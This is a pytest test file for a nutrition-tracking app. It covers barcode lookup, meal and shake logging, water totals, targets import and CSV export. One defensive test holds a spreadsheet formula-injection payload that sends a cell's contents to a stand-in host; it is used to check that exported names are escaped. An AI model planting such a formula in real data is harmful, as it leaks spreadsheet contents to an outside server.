"""Ambrosia's flows on the stand-in store (plan 4a, 4d, 4e, 4f, AM2.2–AM2.6, AM5.2, AM5.4, AM5.5)."""

import asyncio
import copy
import datetime as dt
import json

import pytest
from ambrosiaStandIn import FakeFile, StandInApp, skPage

from ambrosia.actions import mealFinishRowId, waterRowId
from ambrosia.rules.foods import foodRowId
from usefulTestKit import FakeClock, userA

monday = dt.date(2026, 10, 26)
nutella = {"code": "3017620422003", "product_name": "Nutella", "brands": "Ferrero", "product_quantity": 400,
           "product_quantity_unit": "g", "serving_quantity": 15,
           "nutriments": {"energy-kcal_100g": 539, "proteins_100g": 6.3, "fat_100g": 30.9, "carbohydrates_100g": 57.5}}
rye = {"code": "6411401015090", "product_name": "Rye bread", "brands": "Fazer",
       "nutriments": {"energy-kcal_100g": 250, "proteins_100g": 8}}
targetsFile = {
    "format": "ambrosiaTargets", "version": 1, "name": "Bulk from 26 Oct",
    "trainingDay": {"kcal": 3200, "proteinG": 160, "fatG": 90, "carbsG": 440},
    "restDay": {"kcal": 2900, "proteinG": 160, "fatG": 90, "carbsG": 365}, "waterMl": 3000,
    "bulkCheck": {"firstBlockStart": "2026-10-26", "rateKgPerWeek": {"min": 0.15, "max": 0.35}, "stepKcal": 150,
                  "bigStepKcal": 250, "bigGainKg": 2.0, "minWeighIns": 2, "changeMacro": "carbs",
                  "regularWeeks": 8, "bigMissWeeks": 4},
}


def run(coroutine):
    return asyncio.run(coroutine)


@pytest.fixture
def clock():
    return FakeClock(dt.datetime(2026, 10, 26, 11, 0, tzinfo=dt.UTC))


def makeApp(clock, mode="phone", **options):
    return StandInApp(userA, clock, lambda: clock().date(), mode, products={"3017620422003": nutella,
                                                                            "6411401015090": rye}, **options)


def live(app, table):
    return [row for row in app.rows.get(table, {}).values() if not row["deleted"]]


def testSearchingFindsYourFoodsGenericFoodsAndOnThePhonePackagedOnes(clock):
    app = makeApp(clock)
    run(app.search("nutella"))
    results = app.model.results
    assert [found.title for found in results.packaged] == ["Nutella · Ferrero"] and results.packagedNote == ""
    run(app.search("chicken breast"))
    first = app.model.results.generic[0]
    assert first.title == "Chicken breast strips without skin" and first.food.source == "fineli"
    assert first.detail.endswith("per 100 g · Broileri, rintafilee, nahaton, suikale, leike")  # its Finnish name
    assert app.model.results.packagedNote == "Nothing found."


def testThePcViewDoesntSearchPackagedFoodsByName(clock):
    """AM5.2: the PC view searches your foods and the generic foods only."""
    app = makeApp(clock, mode="pc")
    run(app.search("nutella"))
    assert app.model.results.packaged == () and app.model.results.packagedNote == ""
    assert not any("search.openfoodfacts.org" in url for url in app.net.asked)


def testLoggingAFoodMakesItOneOfYoursAndCountsTheDay(clock):
    app = makeApp(clock)
    app.openAdd("lunch")
    run(app.useBarcode("3017620422003"))
    assert app.model.screen == "amount" and app.model.picked.portion == "servings"  # it has a serving size
    run(app.saveAmount("servings", 2, "breakfast"))
    assert app.model.screen == "main"
    [food], [log] = live(app, "foods"), live(app, "foodLogs")
    assert food["id"] == foodRowId(userA, barcode="3017620422003") and food["source"] == "openFoodFacts"
    assert (log["meal"], log["grams"], log["portion"], log["portionCount"]) == ("breakfast", 30.0, "servings", 2.0)
    assert log["kcal"] == 539 and log["name"] == "Nutella" and log["loggedAt"] == clock()
    assert app.model.today.eaten.kcal == pytest.approx(539 * 0.3)
    # The next scan finds it among your foods, without asking Open Food Facts again.
    asked = len(app.net.asked)
    run(app.useBarcode("3017620422003"))
    assert len(app.net.asked) == asked and app.model.screen == "amount"


def testAnUnknownBarcodeOrAShopsCodeIsTypedFromTheLabel(clock):
    app = makeApp(clock)
    app.openAdd("dinner")
    run(app.useBarcode("4002239010306"))  # not in Open Food Facts
    assert app.model.screen == "label" and "isn't in Open Food Facts" in app.model.label.why
    run(app.useBarcode("2000000000008"))  # a shop's own code (AM5.4): Open Food Facts isn't asked
    assert app.model.screen == "label" and "shop's own code" in app.model.label.why
    assert not any("2000000000008" in url for url in app.net.asked)
    run(app.saveLabel({"name": "Deli ham", "kcal": "110", "proteinG": "18,5", "fatG": "4", "carbsG": "1",
                       "packG": "150"}))
    assert app.model.screen == "amount"
    [food] = live(app, "foods")
    assert (food["source"], food["barcode"], food["proteinG"], food["packG"]) == ("label", "2000000000008", 18.5, 150)
    run(app.saveAmount("pack", 0.5, "dinner"))
    assert live(app, "foodLogs")[0]["grams"] == 75
    run(app.useBarcode("2000000000008"))  # now it's yours
    assert app.model.screen == "amount" and app.model.picked.food.name == "Deli ham"


def testAWeighedPackIsFoundWhateverItWeighs(clock):
    """AM11.1: a Finnish weighed pack is typed from the label once, then every pack of it finds that food. The
    amount starts as usual, the pack's weight is kept for the Whole pack button."""
    app = makeApp(clock)
    app.openAdd("dinner")
    run(app.useBarcode("2301234504004"))  # 400 g, a pack Open Food Facts doesn't have (AM13.2)
    assert app.model.screen == "label" and "weighed pack Open Food Facts doesn't have" in app.model.label.why
    assert [url for url in app.net.asked if "code%3A23012345%2A" in url]
    run(app.saveLabel({"name": "Minced beef", "kcal": "180", "proteinG": "20", "fatG": "11", "carbsG": "0"}))
    picked = app.model.picked
    assert app.model.screen == "amount" and (picked.portion, picked.count, picked.weighedG) == ("grams", 100, 400)
    [food] = live(app, "foods")
    assert food["barcode"] == "2301234500006" and food["id"] == foodRowId(userA, barcode="2301234500006")
    run(app.saveAmount("grams", 400, "dinner"))
    app.openAdd("lunch")
    run(app.useBarcode("2301234505230"))  # another pack, 523 g
    picked = app.model.picked
    assert app.model.screen == "amount" and picked.food.name == "Minced beef" and picked.weighedG == 523
    run(app.useBarcode("3017620422003"))  # any other food has no Whole pack
    assert app.model.picked.weighedG is None


chickenPacks = {  # Open Food Facts keeps each weighed pack under its own barcode, weight included
    "2301234506305": {"code": "2301234506305", "product_name": "Kanafilee", "brands": ["xx:pouttu"],
                      "countries": ["en:finland"], "product_quantity": 630,
                      "nutriments": {"energy-kcal_100g": 105, "proteins_100g": 23, "fat_100g": 1.5,
                                     "carbohydrates_100g": 0}},
    "2301234505124": {"code": "2301234505124", "product_name": "Kanafilee", "countries": ["en:finland"],
                      "nutriments": {"energy-kcal_100g": 110}},  # newer but missing values
    "2399999904009": {"code": "2399999904009", "product_name": "Another item", "countries": ["en:finland"],
                      "nutriments": {"energy-kcal_100g": 200, "proteins_100g": 1, "fat_100g": 1,
                                     "carbohydrates_100g": 1}},
}


def testAWeighedPackIsFoundInOpenFoodFactsOnThePhone(clock):
    """AM13.2: the first scan of a weighed pack asks Open Food Facts for any pack of the item. A complete one is
    logged under the item's code, with Whole pack filled from the scanned pack, never the found pack's weight."""
    app = StandInApp(userA, clock, lambda: clock().date(), "phone",
                     products={"2301234506305": chickenPacks["2301234506305"]})
    app.openAdd("dinner")
    run(app.useBarcode("2301234504004"))  # 400 g
    picked = app.model.picked
    assert app.model.screen == "amount" and picked.food.name == "Kanafilee" and picked.food.brand == "Pouttu"
    assert (picked.food.barcode, picked.food.packG, picked.weighedG) == ("2301234500006", None, 400)
    run(app.saveAmount("grams", 400, "dinner"))
    [food] = live(app, "foods")
    assert food["id"] == foodRowId(userA, barcode="2301234500006") and food["source"] == "openFoodFacts"
    asked = len(app.net.asked)
    run(app.useBarcode("2301234505124"))  # another pack: now one of your foods, nothing asked
    assert len(app.net.asked) == asked and app.model.picked.weighedG == 512


def testAWeighedPackWithMissingValuesStartsTheLabel(clock):
    app = StandInApp(userA, clock, lambda: clock().date(), "phone",
                     products={"2301234505124": chickenPacks["2301234505124"]})
    app.openAdd("dinner")
    run(app.useBarcode("2301234504004"))
    label = app.model.label
    assert app.model.screen == "label" and (label.name, label.kcal, label.barcode, label.weighedG) == (
        "Kanafilee", "110", "2301234500006", 400)


def testThePcViewTypesAWeighedPackFromTheLabel(clock):
    """The search behind it lets no web page use it (AM5.2)."""
    app = StandInApp(userA, clock, lambda: clock().date(), "pc", products=chickenPacks)
    app.openAdd("dinner")
    run(app.useBarcode("2301234504004"))
    assert app.model.screen == "label" and app.model.label.weighedG == 400 and not app.net.asked


oats = skPage("6415712000813", "Kotimaista kaurahiutale 1 kg", "Kotimaista",
              {"Energia": "1\u00a0540 kJ / 370 kcal", "Rasvaa": "6,5 g", "Hiilihydraattia": "58 g",
               "Proteiinia": "14 g"})
ryeFromShop = skPage("6411401015090", "Fazer Ruispala 6 kpl 330 g", "Fazer",
                     {"Energia": "1\u00a0010 kJ / 240 kcal", "Rasvaa": "2 g", "Hiilihydraattia": "41 g",
                      "Proteiinia": "9 g"})


def testSKaupatFillsInWhatOpenFoodFactsDoesntHave(clock):
    """AM13.5: on the phone a barcode Open Food Facts doesn't have, or has with values missing, is looked up in
    S-kaupat. Found with all four values, it's logged like any food and saved as S-kaupat's."""
    app = makeApp(clock, shopPages={"6415712000813": oats, "6411401015090": ryeFromShop})
    app.openAdd("breakfast")
    run(app.useBarcode("6415712000813"))  # not in Open Food Facts at all
    picked = app.model.picked
    assert app.model.screen == "amount" and (picked.food.name, picked.food.packG) == ("Kaurahiutale 1 kg", 1000)
    run(app.saveAmount("grams", 80, "breakfast"))
    [food] = live(app, "foods")
    assert (food["source"], food["kcal"], food["proteinG"]) == ("sKaupat", 370, 14)
    app.openAdd("lunch")
    run(app.useBarcode("6411401015090"))  # Open Food Facts lacks its fat and carbs
    assert app.model.screen == "amount" and app.model.picked.food.per100.carbsG == 41
    assert app.model.picked.food.source == "sKaupat"
    asked = len(app.shop.asked)
    run(app.useBarcode("3017620422003"))  # complete in Open Food Facts: S-kaupat isn't asked
    assert app.model.picked.food.name == "Nutella" and len(app.shop.asked) == asked


def testNeitherHasIt(clock):
    app = makeApp(clock)
    app.openAdd("dinner")
    run(app.useBarcode("4002239010306"))
    assert app.model.screen == "label" and "isn't in Open Food Facts or S-kaupat" in app.model.label.why
    run(app.useBarcode("6411401015090"))  # S-kaupat doesn't have it, so Open Food Facts' half starts the label
    assert app.model.label.kcal == "250" and app.model.label.fatG == ""


def testSKaupatOnlyForOrdinaryBarcodesOnThePhone(clock):
    """Shop's own codes and weighed packs never go there, and the PC view never asks it (AM13.5)."""
    app = makeApp(clock)
    app.openAdd("dinner")
    for barcode in ("2000000000008", "2301234504004"):
        run(app.useBarcode(barcode))
    assert app.shop.asked == []
    pc = makeApp(clock, mode="pc", shopPages={"6415712000813": oats})
    pc.openAdd("lunch")
    run(pc.useBarcode("6415712000813"))
    assert pc.model.screen == "label" and pc.shop.asked == []
    assert pc.model.label.why == "Barcode 6415712000813 isn't in Open Food Facts. Type it from the label once, and " \
                                 "the next scan finds it."


def testAChangedSKaupatPageGoesOnTheProblemsPage(clock):
    app = makeApp(clock, shopPages={"6415712000813": "<html>a new design</html>"})
    app.openAdd("breakfast")
    run(app.useBarcode("6415712000813"))
    assert app.model.screen == "label" and "isn't in Open Food Facts or S-kaupat" in app.model.label.why
    assert any("S-kaupat's product page has changed" in entry.plainWords for entry in app.log.entries())


def testMissingValuesStartTheLabelWithWhatsKnown(clock):
    app = makeApp(clock)
    app.openAdd("lunch")
    run(app.useBarcode("6411401015090"))
    label = app.model.label
    assert app.model.screen == "label" and (label.name, label.brand, label.kcal, label.proteinG, label.fatG) == (
        "Rye bread", "Fazer", "250", "8", "")
    run(app.saveLabel({"name": "Rye bread", "kcal": "250", "proteinG": "8", "fatG": "", "carbsG": "45"}))
    assert app.model.notice == "Fill in kcal, protein, fat and carbs per 100 g, as on the label."
    run(app.saveLabel({"name": "Rye bread", "kcal": "250", "proteinG": "8", "fatG": "200", "carbsG": "45"}))
    assert "Fat per 100 g must be between 0 and 100 g" in app.model.notice


def testATypedBarcodeIsChecked(clock):
    app = makeApp(clock, mode="pc")
    run(app.useBarcode("3017620422004"))
    assert app.model.notice == "That barcode's last digit doesn't fit the others: check it against the pack."
    assert app.net.asked == []


def testChangingAndDeletingWhatYouAte(clock):
    app = makeApp(clock)
    app.openAdd("lunch")
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("servings", 1, "lunch"))
    [log] = live(app, "foodLogs")
    run(app.changeLog(log["id"], "snacks", "servings", 3))  # the serving size it was logged with
    [log] = live(app, "foodLogs")
    assert (log["meal"], log["grams"], log["portionCount"]) == ("snacks", 45.0, 3.0)
    run(app.changeLog(log["id"], "snacks", "grams", 20))
    assert live(app, "foodLogs")[0]["grams"] == 20 and live(app, "foodLogs")[0]["portionCount"] is None
    run(app.deleteLog(log["id"]))
    assert live(app, "foodLogs") == [] and app.model.today.eaten.kcal == 0


def testWaterAddsUpOnOneRowADay(clock):
    app = makeApp(clock)
    for _ in range(3):
        run(app.addWater())
    [row] = live(app, "water")
    assert row["ml"] == 750 and row["id"] == waterRowId(userA, monday) and app.model.today.waterMl == 750
    run(app.setWater(monday, 25_000))
    assert "from 0 to 20,000" in app.model.notice


def testImportingTargetsShowsThemFirstThenApplies(clock):
    app = makeApp(clock)
    bad = copy.deepcopy(targetsFile)
    bad["restDay"]["kcal"] = "lots"
    app.checkTargets(json.dumps(bad).encode())
    assert app.model.screen == "importTargets" and app.model.targetsCheck.targets is None
    run(app.confirmTargets())
    assert live(app, "dietTargets") == []
    app.services.filePicker.next = [FakeFile(json.dumps(targetsFile).encode())]
    run(app.pickTargetsFile())
    assert app.model.targetsCheck.problems == ()
    run(app.confirmTargets())
    [row] = live(app, "dietTargets")
    assert row["effectiveDate"] == monday and row["targetsJson"] == targetsFile
    assert app.model.screen == "main" and app.model.tab == "targets"
    assert app.model.today.targets.kcal == 3200 and app.model.today.waterTargetMl == 3000  # a Monday, no plan: training
    assert app.model.targets.name == "Bulk from 26 Oct" and app.model.targets.firstBlockStart == monday


def plansRow(week):
    return {"id": "11111111-1111-1111-1111-111111111111", "deleted": False, "effectiveDate": dt.date(2026, 10, 1),
            "importedAt": dt.datetime(2026, 10, 1, tzinfo=dt.UTC), "planJson": {"week": week}}


def testTheWeekCountsEachDayAgainstItsOwnTarget(clock):
    workout, rest, flex = {"exercises": []}, {"restDay": True}, {"makeUp": ["monday"]}
    rows = {"plans": [plansRow([workout] * 5 + [flex, rest])],
            "dietTargets": [{"id": "22222222-2222-2222-2222-222222222222", "deleted": False,
                             "importedAt": dt.datetime(2026, 10, 25, tzinfo=dt.UTC),
                             "effectiveDate": dt.date(2026, 10, 25), "targetsJson": targetsFile}],
            "bodyWeight": [{"id": f"w{day}", "deleted": False, "date": monday + dt.timedelta(day), "weightKg": kg}
                           for day, kg in ((-6, 79.0), (-4, 79.2), (0, 79.4), (2, 79.6))]}
    clock.now = dt.datetime(2026, 10, 28, 20, 0, tzinfo=dt.UTC)  # Wednesday
    app = makeApp(clock, rows=rows)
    app.openAdd("lunch", monday)
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("grams", 100, "lunch"))
    week = app.model.week
    assert [day.kind for day in week.days] == ["training"] * 5 + ["rest", "rest"]  # Saturday's flex: not trained
    assert week.days[0].kcal == 539 and week.days[0].logged and not week.days[1].logged
    assert week.averageKcal == 539 and week.averageTargetKcal == 3200  # only days with food logged count
    assert (week.weightKg, week.weighIns, week.weightChangeKg) == (79.5, 2, 0.4)
    assert week.days[5].target.kcal == 2900 and week.days[2].upcoming is False and week.days[3].upcoming


def testHistoryEditsTheLast7DaysOnThePhoneAndAnyDayOnThePc(clock):
    app = makeApp(clock)
    app.openHistory()
    assert app.model.screen == "history" and app.model.historyDays[0].date == monday
    app.editDay(monday - dt.timedelta(days=6))
    assert app.model.historyDay.editable
    app.editDay(monday - dt.timedelta(days=7))
    assert not app.model.historyDay.editable
    pc = makeApp(clock, mode="pc")
    pc.openHistory()
    assert pc.model.screen == "main" and pc.model.tab == "history"
    pc.editDay(dt.date(2026, 1, 3))
    assert pc.model.historyDay.editable
    pc.openAdd("lunch", dt.date(2026, 1, 3))
    run(pc.useBarcode("3017620422003"))
    run(pc.saveAmount("grams", 50, "lunch"))
    assert live(pc, "foodLogs")[0]["date"] == dt.date(2026, 1, 3) and pc.model.screen == "history"


def testScanningOnThePhone(clock):
    app = makeApp(clock)
    app.openAdd("snacks")
    app.services.scanner.next = {"status": "ok", "barcode": "3017620422003", "format": "EAN_13"}
    run(app.scan())
    assert app.model.screen == "amount" and app.model.picked.meal == "snacks"
    app.services.scanner.next = {"status": "error", "errorType": "camera", "message": "no camera"}
    run(app.scan())
    assert app.model.notice == "The scanner couldn't start. Type the barcode instead."


def testRecentHasTheSameAgainInOneTap(clock):
    """4a: Recent foods re-log in one tap, with the amount you had last time."""
    app = makeApp(clock)
    app.openAdd("breakfast")
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("servings", 2, "breakfast"))
    clock.advance(hours=6)
    app.openAdd("snacks")
    [recent] = app.model.recent
    assert recent.last.portion == "servings" and recent.last.portionCount == 2
    run(app.again(recent))
    logs = sorted(live(app, "foodLogs"), key=lambda row: row["loggedAt"])
    assert [(row["meal"], row["grams"]) for row in logs] == [("breakfast", 30.0), ("snacks", 30.0)]
    assert app.model.screen == "main"


def testTheReadableHistoryHasEveryEntryAndEveryDay(clock):
    """AM5.6: food.csv and days.csv for the backups' history file and Export CSV, numbers as a spreadsheet wants them
    (340, not 34)."""
    app = makeApp(clock)
    app.checkTargets(json.dumps(targetsFile).encode())
    run(app.confirmTargets())
    app.openAdd("dinner")
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("grams", 63.08, "dinner"))  # 340 kcal
    run(app.addWater())
    files = app.state.historyFiles(monday)
    assert files["food.csv"].splitlines() == [
        "date,meal,food,brand,amount,grams or ml,kcal,protein g,fat g,carbs g",
        "2026-10-26,dinner,Nutella,Ferrero,63.1 g,63.1,340,4,19.5,36.3"]
    assert files["days.csv"].splitlines() == [
        "date,day,kcal,protein g,fat g,carbs g,target kcal,target protein g,target fat g,target carbs g,water ml",
        "2026-10-26,training,340,4,19.5,36.3,3200,160,90,440,250"]


def testAFoodNameCantRunAsAFormulaInFoodCsv():
    """SR1.5: anyone can edit Open Food Facts, so a name or brand starting with = + - or @ gets a ' in front in the
    readable food.csv, and stays as it is everywhere else."""
    import csv
    import io

    from ambrosia.rules.foods import LoggedFood, Values
    from ambrosia.rules.history import readableFiles

    def row(name, brand):
        logged = LoggedFood("l1", monday, "lunch", dt.datetime(2026, 10, 26, 12, tzinfo=dt.UTC), "f1", name,
                            Values(100, 10, 5, 2), 100.0, brand)
        files = readableFiles([logged], {}, lambda date: "training", lambda date, kind: None, monday)
        return list(csv.reader(io.StringIO(files["food.csv"])))[1][2:4]

    assert row('=WEBSERVICE("https://x.example/"&A1)', "@Brand") == ["'=WEBSERVICE(\"https://x.example/\"&A1)",
                                                                    "'@Brand"]
    assert row("+1", "-Brand") == ["'+1", "'-Brand"]
    assert row("Rahka 0%", "Ingman") == ["Rahka 0%", "Ingman"]


# --- The protein shake (AM12.3) -------------------------------------------------------------------

def shakeLogs(app):
    from ambrosia.rules.shake import shakeFoodId
    return [row for row in live(app, "foodLogs") if row["foodId"] == shakeFoodId(userA)]


def testAShakeIsLoggedWithItsOwnProteinAndTheShakeKeepsItsValues(clock):
    from ambrosia.rules.shake import placeholder, shakeFoodId
    app = makeApp(clock)
    app.openAdd("breakfast")
    app.openShake()
    assert app.model.screen == "shake" and app.model.shake.proteinG == placeholder.proteinG
    run(app.saveShakeEntry(27, "breakfast"))
    assert app.model.screen == "main"
    [food] = [row for row in live(app, "foods") if row["id"] == shakeFoodId(userA)]
    assert (food["servingG"], food["proteinG"], food["kcal"]) == (30, 80, 400)  # the placeholders, per 100 g
    [log] = shakeLogs(app)
    assert (log["meal"], log["portion"], log["portionCount"], log["grams"]) == ("breakfast", "servings", 1, 30)
    assert log["proteinG"] == 90 and log["kcal"] == 400 and log["name"] == "Protein shake"
    assert app.model.today.eaten.proteinG == pytest.approx(27) and app.model.today.eaten.kcal == pytest.approx(120)


def testSettingThePowdersValues(clock):
    """AM12.3: the placeholders until you set yours. Shakes logged before keep what they had, like any food."""
    from ambrosia.rules.shake import ShakeValues
    app = makeApp(clock)
    app.openAdd("lunch")
    app.openShake()
    run(app.saveShakeEntry(24, "lunch"))
    assert app.model.shakeIsPlaceholder
    app.openAdd("dinner")
    app.openShake()
    assert run(app.saveShakeValues({"powderG": "35", "kcal": "140", "proteinG": "27,5", "fatG": "2",
                                    "carbsG": "4"}))
    assert app.model.shakeValues == ShakeValues(35, 140, 27.5, 2, 4) and not app.model.shakeIsPlaceholder
    assert app.model.shake.proteinG == 27.5  # the shake being added starts from the new value
    run(app.saveShakeEntry(26, "dinner"))
    first, second = sorted(shakeLogs(app), key=lambda row: row["meal"] != "lunch")
    assert first["grams"] == 30 and first["kcal"] == 400  # as logged
    assert second["grams"] == 35 and second["kcal"] == 400 and second["proteinG"] == pytest.approx(74.29)


def testShakeValuesAndProteinThatCantBeAreRefused(clock):
    app = makeApp(clock)
    app.openAdd("lunch")
    app.openShake()
    assert not run(app.saveShakeValues({"powderG": "30", "kcal": "120", "proteinG": "28", "fatG": "2",
                                        "carbsG": "3"}))
    assert "can't weigh more than the 30 g of powder" in app.model.notice
    assert not run(app.saveShakeValues({"powderG": "30", "kcal": "", "proteinG": "24", "fatG": "2", "carbsG": "3"}))
    assert app.model.notice.startswith("Fill in the powder")
    run(app.saveShakeEntry(31, "lunch"))
    assert "between 0 and the 30 g of powder" in app.model.notice and shakeLogs(app) == []
    assert app.model.screen == "shake"


def testALoggedShakeOpensToChangeItsProteinAndMealOrDelete(clock):
    app = makeApp(clock)
    app.openAdd("breakfast")
    app.openShake()
    run(app.saveShakeEntry(22, "breakfast"))
    [entry] = app.model.today.meals["breakfast"]
    app.openLog(entry)
    assert app.model.screen == "shake" and app.model.shake.proteinG == 22 and app.model.shake.logId == entry.logId
    run(app.saveShakeEntry(25, "snacks"))
    [log] = shakeLogs(app)
    assert log["meal"] == "snacks" and log["proteinG"] == pytest.approx(83.33) and log["kcal"] == 400
    app.openLog(app.model.today.meals["snacks"][0])
    app.back()
    assert app.model.screen == "main"
    app.openLog(app.model.today.meals["snacks"][0])
    run(app.deleteOpened())
    assert shakeLogs(app) == [] and app.model.screen == "main"


def testTheShakeFoundAmongYourFoodsOrAgainFromRecent(clock):
    """Picked from a search it opens its own screen. Recent's one tap is the same flavour again."""
    app = makeApp(clock)
    app.openAdd("breakfast")
    app.openShake()
    run(app.saveShakeEntry(21, "breakfast"))
    app.openAdd("lunch")
    run(app.search("protein shake"))
    [found] = app.model.results.yours
    app.pickFound(found)
    assert app.model.screen == "shake" and app.model.shake.meal == "lunch"
    app.openAdd("dinner")
    [again] = [item for item in app.model.recent if item.title == "Protein shake"]
    run(app.again(again))
    dinner = [row for row in shakeLogs(app) if row["meal"] == "dinner"]
    assert len(dinner) == 1 and dinner[0]["proteinG"] == 70  # 21 g again


# --- Water that adds itself (AM12.4, AM12.5) ------------------------------------------------------

def testEachShakeAddsItsWaterAndADeletedOneTakesItBack(clock):
    app = makeApp(clock)
    for meal in ("breakfast", "snacks"):
        app.openAdd(meal)
        app.openShake()
        run(app.saveShakeEntry(24, meal))
    water = app.model.today.water
    assert (water.byHandMl, water.shakes, water.totalMl) == (0, 2, 1200) and app.model.today.waterMl == 1200
    run(app.addWater())
    assert app.model.today.waterMl == 1450 and app.state.water[app.localToday()] == 250  # only what you added
    app.openLog(app.model.today.meals["snacks"][0])
    run(app.deleteOpened())
    assert app.model.today.waterMl == 850
    run(app.setWater(app.localToday(), 100))  # the pencil sets what you added, the shake's stays
    assert app.model.today.waterMl == 700 and app.state.water[app.localToday()] == 100


def testAShakeUnderWorkoutAddsNoWater(clock):
    """AM15.3: the finished workout's 1.3 L already covers it, so a shake under Workout only counts its food. Moved
    to another meal it brings its 600 ml, and days.csv agrees."""
    app = makeApp(clock)
    app.openAdd("workout")
    app.openShake()
    run(app.saveShakeEntry(24, "workout"))
    today = app.model.today
    assert today.eaten.proteinG == pytest.approx(24) and today.meals["workout"]
    assert (today.water.shakes, today.waterMl) == (0, 0)
    assert app.state.historyFiles(app.localToday())["days.csv"].splitlines()[1].endswith(",0")
    app.openLog(app.model.today.meals["workout"][0])
    run(app.saveShakeEntry(24, "breakfast"))
    assert app.model.today.waterMl == 600


def testWorkoutIsLeftOutOnRestDays(clock):
    """AM15.2: a rest day, and the flex day before you've trained on it, show and offer no Workout. Something
    already logged under it keeps it there, so it never goes missing."""
    workout, rest, flex = {"exercises": []}, {"restDay": True}, {"makeUp": ["monday"]}
    app = makeApp(clock, rows={"plans": [plansRow([workout] * 5 + [flex, rest])]})
    saturday, sunday = monday + dt.timedelta(days=5), monday + dt.timedelta(days=6)
    assert app.model.today.shownMeals == ("workout", "breakfast", "lunch", "dinner", "snacks")
    assert app.mealsOffered(monday) == ("workout", "breakfast", "lunch", "dinner", "snacks")
    for day in (saturday, sunday):
        assert app.state.dayView(day, monday).shownMeals == ("breakfast", "lunch", "dinner", "snacks")
        assert app.mealsOffered(day) == ("breakfast", "lunch", "dinner", "snacks")
        assert app.mealsOffered(day, "workout")[0] == "workout"  # an entry already there keeps its meal
    app.openAdd("workout", sunday)
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("grams", 30, "workout"))
    assert app.state.dayView(sunday, monday).shownMeals[0] == "workout"


def testAFinishedTalonWorkoutThatCountsAdds13Litres(clock):
    from ambrosiaStandIn import talonRows, talonWorkout
    today = clock().date()
    app = makeApp(clock, rows=talonRows(talonWorkout(today)))
    assert app.model.today.water.workout and app.model.today.waterMl == 1300


def testNotBeforeFinishOrMidnight(clock):
    """Past 70% Talon counts it at once, but the water waits for Finish or the day being over (AM12.4)."""
    from ambrosiaStandIn import talonRows, talonWorkout
    today = clock().date()
    app = makeApp(clock, rows=talonRows(talonWorkout(today, finished=False)))
    assert app.model.today.waterMl == 0
    clock.advance(days=1)
    app.refresh()
    assert app.state.dayWater(today, clock().date()).totalMl == 1300


def testAWorkoutThatDoesntCountAddsNothing(clock):
    """More than 30% skipped or not done (WD4.1): finished or not, no water."""
    from ambrosiaStandIn import talonRows, talonWorkout
    today = clock().date()
    app = makeApp(clock, rows=talonRows(talonWorkout(today, done=6)))
    assert app.model.today.waterMl == 0
    app = makeApp(clock, rows=talonRows(talonWorkout(today, done=7)))  # exactly 30%: it counts
    assert app.model.today.waterMl == 1300


def testAWorkoutTakenAwayTakesItsWater(clock):
    """AM12.5: its last entry taken back or Delete this workout in Talon marks it deleted, and the 1.3 L goes."""
    from ambrosiaStandIn import talonRows, talonWorkout
    today = clock().date()
    app = makeApp(clock, rows=talonRows(talonWorkout(today)))
    for table, rows in talonWorkout(today, deleted=True).items():  # Talon's change, as the next sync brings it
        for row in rows:
            app.rows[table][row["id"]] = row
    app.refresh()
    assert app.model.today.waterMl == 0


def testTheReadableHistoryHasEachDaysWholeWater(clock):
    """days.csv's water is the day's total, shakes and Talon's workout included, and a day with only a workout is
    there too."""
    from ambrosiaStandIn import talonRows, talonWorkout
    today = clock().date()
    app = makeApp(clock, rows=talonRows(talonWorkout(today - dt.timedelta(days=1))))
    app.openAdd("breakfast")
    app.openShake()
    run(app.saveShakeEntry(24, "breakfast"))
    run(app.addWater())
    days = app.state.historyFiles(today)["days.csv"].splitlines()
    assert days[1].startswith(f"{today - dt.timedelta(days=1)},") and days[1].endswith(",1300")
    assert days[2].startswith(f"{today},") and days[2].endswith(",850")


def testCopyAMealLogsTheSameFoodsAndAmountsIntoTheMealYoureAddingTo(clock):
    """AM14.2: each entry as it was logged, in the same order, into the meal and day being added to. A shake keeps
    its own protein and brings its water. The meal it came from stays as it was."""
    app = makeApp(clock)
    app.openAdd("breakfast")
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("servings", 2, "breakfast"))
    clock.advance(minutes=5)
    app.openAdd("breakfast")
    app.openShake()
    run(app.saveShakeEntry(27, "breakfast"))
    clock.advance(days=1)
    tuesday = app.localToday()
    app.openAdd("lunch")
    app.openCopy()
    assert app.model.screen == "copy"
    [past] = app.model.copyMeals
    assert (past.date, past.meal, len(past.entries)) == (monday, "breakfast", 2)
    run(app.copyMeal(past))
    assert app.model.screen == "main" and app.model.copyMeals == ()
    copied = sorted((row for row in live(app, "foodLogs") if row["date"] == tuesday), key=lambda row: row["loggedAt"])
    original = sorted((row for row in live(app, "foodLogs") if row["date"] == monday), key=lambda row: row["loggedAt"])
    columns = ("foodId", "portion", "portionCount", "grams", "name", "brand", "unit", "kcal", "proteinG", "fatG", "carbsG")
    assert [[row[column] for column in columns] for row in copied] == [[row[column] for column in columns]
                                                                      for row in original]
    assert [row["meal"] for row in copied] == ["lunch", "lunch"] and len(original) == 2
    assert {row["id"] for row in copied}.isdisjoint(row["id"] for row in original)
    assert app.model.today.eaten.proteinG == pytest.approx(27 + 30 * 0.063)  # the shake's own 27 g came along
    assert app.model.today.water.shakes == 1 and app.model.today.waterMl == 600


def testCopyAMealIntoADayInHistoryAndBack(clock):
    """AM14.2: from History's day editor the copy goes to that day and back to it, and back from the list leads to
    the add screen."""
    app = makeApp(clock, mode="pc")
    app.openAdd("dinner")
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("grams", 50, "dinner"))
    clock.advance(days=3)
    app.openHistory()
    app.editDay(monday + dt.timedelta(days=1))
    app.openAdd("lunch", monday + dt.timedelta(days=1))
    app.openCopy()
    app.back()
    assert app.model.screen == "add"
    app.openCopy()
    [past] = app.model.copyMeals  # Monday's dinner, the day before the one being edited
    run(app.copyMeal(past))
    assert app.model.screen == "history"
    assert [row["grams"] for row in live(app, "foodLogs") if row["date"] == monday + dt.timedelta(days=1)] == [50]


def testCopyingAMealThatsGoneIsRefused(clock):
    app = makeApp(clock)
    app.openAdd("breakfast")
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("grams", 50, "breakfast"))
    app.openAdd("lunch")
    app.openCopy()
    [past] = app.model.copyMeals
    run(app.deleteLog(past.entries[0].logId))
    run(app.copyMeal(past))
